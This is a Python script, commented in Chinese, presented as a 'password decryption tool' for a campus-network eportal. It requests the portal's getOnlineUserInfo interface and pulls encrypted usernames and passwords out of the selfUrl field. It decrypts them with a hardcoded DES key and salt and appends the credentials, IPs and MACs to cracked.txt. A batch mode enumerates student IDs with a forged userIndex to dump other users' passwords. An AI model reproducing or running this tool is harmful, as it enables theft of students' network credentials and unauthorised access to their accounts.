#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
密码解密工具 v3
双击自动模式：检查外网 -> 请求接口 -> 解密密码 -> 显示结果
"""

import sys
import re
import os
import urllib.parse
from hashlib import md5
from pyDes import des, CBC

# ======== 解密核心 ========

SALT = b'\xc7\x73\x21\x8c\x7e\xc8\xee\x99'
ITERATIONS = 20
PASSWORD_KEY = '12'

def get_derived_key():
    m = md5()
    m.update(PASSWORD_KEY.encode())
    m.update(SALT)
    result = m.digest()
    for i in range(1, ITERATIONS):
        m = md5()
        m.update(result)
        result = m.digest()
    return result[:8], result[8:]

def decrypt(text: str) -> str:
    """PBEWithMD5AndDES 解密"""
    key, iv = get_derived_key()
    encrypted = bytes.fromhex(text)
    encoder = des(key, CBC, iv)
    raw = encoder.decrypt(encrypted)
    padding = raw[-1]
    return raw[:-padding].decode('utf-8')

# ======== 工具函数 ========

def gbk_decode(text: str) -> str:
    """尝试 GBK 解码乱码中文"""
    if not text:
        return ""
    try:
        return text.encode('latin1').decode('gbk')
    except:
        return text

def print_banner():
    """打印程序标题"""
    print("密码解密工具 ")
    #print(" getOnlineUserInfo 接口 -> 解析 selfUrl -> 解明文\n")

def print_usage():
    """打印用法"""
    print("用法:")
    print("  decode.exe <name_enc> <pwd_enc>                          # 直接解加密字符串")
    print("  decode.exe <selfUrl>                                     # 解 selfUrl 中的参数")
    print("  decode.exe <getOnlineUserInfo_url>                       # 自动请求接口并解密")
    print("  decode.exe <getOnlineUserInfo_url> -u <userIndex>        # 带指定 userIndex 请求")
    print("  decode.exe batch <base_url> <start_id> <end_id>          # 批量枚举学号")
    print()
    print("  直接双击运行（无参数）: 自动检测当前校园网登录状态并 dump 密码")

def pause_exit():
    """暂停等待按键（防止 cmd 自动关闭）"""
    print("\n按回车键退出...")
    try:
        input()
    except:
        pass

# ======== 网络请求 ========

def http_get(url: str, timeout: int = 5) -> tuple:
    """GET 请求，返回 (成功?, 响应文本 或 错误信息)"""
    import urllib.request
    try:
        req = urllib.request.Request(url, headers={
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            body = resp.read().decode('utf-8', errors='replace')
            return True, body
    except Exception as e:
        return False, str(e)


def check_network() -> bool:
    """检查外网是否连通"""
    print("[*] 检查网络连通性...")
    for target in ["http://connect.rom.miui.com/generate_204",
                    "http://www.baidu.com",
                    "http://114.114.114.114"]:
        ok, msg = http_get(target, timeout=3)
        if ok:
            print("[+] 外网连通\n")
            return True
    print("[-] 外网不通（可能未登录）\n")
    return False


# ======== 核心逻辑 ========

def parse_selfurl(selfurl: str):
    """从 selfUrl 提取 name/password 并解密"""
    qs = urllib.parse.parse_qs(urllib.parse.urlparse(selfurl).query)
    name_enc = qs.get('name', [''])[0]
    pwd_enc = qs.get('password', [''])[0]

    if not name_enc or not pwd_enc:
        print("[-] selfUrl 中没有找到 name 或 password 参数")
        return None, None

    # 检查是否包含非法字符（如省略号 …）
    import re
    if not re.match(r'^[0-9a-fA-F]+$', name_enc):
        print("[-] name_enc 包含非十六进制字符: %s" % repr(name_enc))
        name = None
    else:
        try:
            name = decrypt(name_enc)
        except Exception as e:
            print("[-] name 解密失败: %s" % e)
            name = None

    if not re.match(r'^[0-9a-fA-F]+$', pwd_enc):
        print("[-] pwd_enc 包含非十六进制字符: %s" % repr(pwd_enc))
        pwd = None
    else:
        try:
            pwd = decrypt(pwd_enc)
        except Exception as e:
            print("[-] password 解密失败: %s" % e)
            pwd = None

    return name, pwd


def dump_user_info(data: dict) -> tuple:
    """打印用户信息并解密密码"""
    if not data:
        return None, None

    print("=" * 50)
    print("用户信息")

    key_fields = [
        ('result', '状态'),
        ('userName', '用户名'),
        ('userId', '学号'),
        ('userIp', 'IP 地址'),
        ('userMac', 'MAC 地址'),
        ('userGroup', '用户组'),
        ('service', '服务'),
    ]

    service = data.get('service', '')

    for key, label in key_fields:
        val = data.get(key)
        if val and str(val).strip():
            display = gbk_decode(str(val))
            print("  %s: %s" % (label, display))

    if service:
        print("  服务名称: %s" % gbk_decode(service))

    selfurl = data.get('selfUrl', '')
    if selfurl:
        print("\n[*] 正在解密...")
        name, pwd = parse_selfurl(selfurl)
        if name and pwd:
            # 先存文件
            saved = False
            try:
                with open('cracked.txt', 'a', encoding='utf-8') as f:
                    ip = data.get('userIp', '')
                    mac = data.get('userMac', '')
                    f.write("%s\t%s\t%s\t%s\n" % (name, pwd, ip, mac))
                saved = True
            except:
                pass

            # 再显示
            print()
            print("=" * 50)
            print("[OK] 解密成功！")
            print("  账号: %s" % name)
            print("  密码: %s" % pwd)
            print("=" * 50)
            if saved:
                print("[+] 已保存到 cracked.txt")

            return name, pwd
        else:
            print("[-] 解密失败，selfUrl 参数可能不完整")
    else:
        print("\n[-] 响应中没有 selfUrl 字段\n")

    return None, None


def auto_dump():
    """自动模式：检测 -> 请求 -> 解密"""
    print()

    # 1. 检测外网
    online = check_network()

    # 2. 检测 Portal 接口
    portal_url = "http://[PORTAL_SERVER]/eportal/InterFace.do?method=getOnlineUserInfo"
    print("[*] 检测 Portal 接口: %s" % portal_url)
    ok, body = http_get(portal_url, timeout=5)

    if not ok:
        print("[-] Portal 接口不可达，可能不在校园网环境")
        if not online:
            print("[-] 外网不通，请先连接校园网")
        print()
        print_usage()
        pause_exit()
        return

    print("[+] Portal 接口可达\n")

    # 3. 用空 userIndex 请求（当前在线用户）
    test_url = "%s&userIndex=" % portal_url
    print("[*] 请求 getOnlineUserInfo...")
    ok, body = http_get(test_url, timeout=5)

    if not ok:
        print("[-] 请求失败: %s" % body)
        print("[-] 尝试直接请求接口...")
        ok, body = http_get(portal_url, timeout=5)

    if not ok:
        print("[-] 所有请求均失败: %s" % body)
        pause_exit()
        return

    # 4. 解析 JSON
    import json
    try:
        data = json.loads(body)
    except json.JSONDecodeError:
        print("[-] JSON 解析失败")
        if isinstance(body, str):
            print("原始响应:\n%s" % body[:300])
        pause_exit()
        return

    # 5. 显示并解密
    dump_user_info(data)

    # 6. 暂停
    pause_exit()


# ======== userIndex 构造 ========

KNOWN_MD5_PREFIX = "a3b6ed816d5bce0e2e3fa59d7fc84c7f"

def build_userindex(ip: str, student_id: str = ""):
    if student_id:
        return "%s_%s_%s" % (KNOWN_MD5_PREFIX, ip, student_id)
    return "%s_%s" % (KNOWN_MD5_PREFIX, ip)


# ======== 主入口 ========

def main():
    # 处理 stdout 编码
    try:
        if sys.stdout.encoding and sys.stdout.encoding.upper() != 'UTF-8':
            sys.stdout.reconfigure(encoding='utf-8')
    except:
        pass

    # 无参数 -> 自动模式
    if len(sys.argv) < 2 or (len(sys.argv) == 2 and sys.argv[1] in ['-h', '--help', '/?']):
        print_banner()
        if len(sys.argv) < 2:
            auto_dump()
        else:
            print_usage()
            pause_exit()
        return

    args = sys.argv[1:]

    # === 模式: batch 批量枚举 ===
    if args[0] == 'batch' and len(args) >= 4:
        base_url = args[1]
        start_id = int(args[2])
        end_id = int(args[3])

        print("[*] 批量枚举模式: %d -> %d" % (start_id, end_id))
        for sid in range(start_id, end_id + 1):
            student_id = str(sid)
            user_index = build_userindex("[USER_IP]", student_id)
            url = "%s&userIndex=%s" % (base_url, urllib.parse.quote(user_index))

            ok, body = http_get(url, timeout=5)
            if ok:
                import json
                try:
                    data = json.loads(body)
                    if data:
                        print("\n[+] 学号 %s 返回数据" % student_id)
                        dump_user_info(data)
                except:
                    pass

            import time
            time.sleep(1.5)
        return

    # === 模式: 直接传两个加密字符串 ===
    if len(args) >= 2 and not args[0].startswith('http'):
        name_enc, pwd_enc = args[0], args[1]
        name = decrypt(name_enc)
        pwd = decrypt(pwd_enc)
        print("\n[OK] 解密结果:")
        print("  账号: %s" % name)
        print("  密码: %s" % pwd)
        pause_exit()
        return

    # === 模式: 传 URL ===
    url = args[0]
    user_index = None

    if '-u' in args:
        idx = args.index('-u')
        if idx + 1 < len(args):
            user_index = args[idx + 1]

    if 'userIndex=' in url:
        parsed = urllib.parse.urlparse(url)
        qs = urllib.parse.parse_qs(parsed.query)
        user_index = qs.get('userIndex', [None])[0]

    if user_index:
        full_url = url
        if 'userIndex=' not in full_url:
            sep = '&' if '?' in url else '?'
            full_url = "%s%suserIndex=%s" % (url, sep, urllib.parse.quote(user_index))
    else:
        full_url = url

    if 'InterFace.do' in full_url or 'getOnlineUserInfo' in full_url:
        print("[*] 检测到 getOnlineUserInfo 接口")
        ok, body = http_get(full_url, timeout=10)
        if ok:
            import json
            try:
                data = json.loads(body)
                dump_user_info(data)
            except json.JSONDecodeError:
                print("[-] JSON 解析失败:\n%s" % body[:300])
        else:
            print("[-] 请求失败: %s" % body)
        pause_exit()
    else:
        # 直接当 selfUrl 解
        name, pwd = parse_selfurl(full_url)
        if name and pwd:
            print("\n[OK] 解密结果:")
            print("  账号: %s" % name)
            print("  密码: %s" % pwd)
        pause_exit()


if __name__ == '__main__':
    main()
